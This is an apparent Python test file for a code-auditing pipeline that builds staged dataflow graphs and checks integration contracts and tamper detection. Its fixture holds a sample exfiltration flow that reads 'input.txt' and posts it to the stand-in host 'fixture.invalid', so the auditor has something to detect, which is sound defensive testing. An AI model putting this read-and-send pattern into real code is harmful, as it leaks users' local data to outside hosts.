from __future__ import annotations

import json
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from auditor.graph.mg1_ast import build_mg1_graph
from auditor.graph.mg2_builder import build_mg2a_operations
from auditor.graph.mg2_integration import (
    MG3_INPUT_INTERFACE_VERSION,
    build_mg2_integration,
    validate_mg2_integration,
)
from auditor.graph.mg2b_builder import build_mg2b_dataflow
from auditor.graph.mg2c_builder import build_mg2c_assessments
from tests.test_graph_mg1 import create_fixture


class MG2IntegrationTests(unittest.TestCase):
    def _build_stages(self, root: Path) -> tuple[Path, Path, Path, Path]:
        source = (
            "from pathlib import Path\n"
            "import requests\n"
            "data = Path('input.txt').read_text()\n"
            "requests.post('https://fixture.invalid', data=data)\n"
        )
        p1_dir, archive_path, mg0_dir = create_fixture(
            root,
            {("case_1", "main.py"): source, ("case_2", "SKILL.md"): "No Python source.\n"},
        )
        protected = root / "protected"
        mg1_dir = root / "mg1"
        build_mg1_graph(
            mg0_dir=mg0_dir, p1_dir=p1_dir, archive_path=archive_path,
            output_dir=mg1_dir, protected_dataset_root=protected,
        )
        mg2a_dir = root / "mg2a"
        build_mg2a_operations(
            mg1_dir=mg1_dir, p1_dir=p1_dir, archive_path=archive_path,
            output_dir=mg2a_dir, protected_dataset_root=protected,
        )
        mg2b_dir = root / "mg2b"
        build_mg2b_dataflow(
            mg2a_dir=mg2a_dir, p1_dir=p1_dir, archive_path=archive_path,
            output_dir=mg2b_dir, protected_dataset_root=protected,
        )
        mg2c_dir = root / "mg2c"
        build_mg2c_assessments(
            mg2a_dir=mg2a_dir, mg2b_dir=mg2b_dir,
            output_dir=mg2c_dir, protected_dataset_root=protected,
        )
        return mg1_dir, mg2a_dir, mg2b_dir, mg2c_dir

    def test_build_validate_and_publish_compact_mg3_contract(self) -> None:
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            mg1, mg2a, mg2b, mg2c = self._build_stages(root)
            output = root / "integration"
            result = build_mg2_integration(
                mg1_dir=mg1, mg2a_dir=mg2a, mg2b_dir=mg2b, mg2c_dir=mg2c,
                output_dir=output, protected_dataset_root=root / "protected",
            )
            self.assertEqual(result["validation_status"], "valid")
            self.assertEqual(result["flow_count"], 1)
            report = validate_mg2_integration(output)
            self.assertEqual(report["status"], "valid")
            contract = json.loads((output / "mg3_input_contract.json").read_text(encoding="utf-8"))
            self.assertEqual(contract["interface_version"], MG3_INPUT_INTERFACE_VERSION)
            self.assertTrue(contract["graph_contract"]["base_graph_is_referenced_not_copied"])
            self.assertEqual(contract["tables"]["operations"]["primary_key"], ["operation_id"])
            self.assertFalse(any(output.glob("*.parquet")))

    def test_rejects_cross_stage_provenance_mismatch(self) -> None:
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            mg1, mg2a, mg2b, mg2c = self._build_stages(root)
            manifest_path = mg2c / "policy_manifest.json"
            manifest = json.loads(manifest_path.read_text(encoding="utf-8"))
            manifest["source_artifacts"]["mg2b_dataflow_candidates"]["sha256"] = "0" * 64
            manifest_path.write_text(json.dumps(manifest), encoding="utf-8")
            with self.assertRaisesRegex(ValueError, "MG2 integration validation failed"):
                build_mg2_integration(
                    mg1_dir=mg1, mg2a_dir=mg2a, mg2b_dir=mg2b, mg2c_dir=mg2c,
                    output_dir=root / "integration", protected_dataset_root=root / "protected",
                )

    def test_validator_detects_modified_contract(self) -> None:
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            mg1, mg2a, mg2b, mg2c = self._build_stages(root)
            output = root / "integration"
            build_mg2_integration(
                mg1_dir=mg1, mg2a_dir=mg2a, mg2b_dir=mg2b, mg2c_dir=mg2c,
                output_dir=output, protected_dataset_root=root / "protected",
            )
            contract_path = output / "mg3_input_contract.json"
            contract_path.write_text(contract_path.read_text(encoding="utf-8") + " ", encoding="utf-8")
            with self.assertRaisesRegex(ValueError, "Integration output artifact mismatch"):
                validate_mg2_integration(output)


if __name__ == "__main__":
    unittest.main()
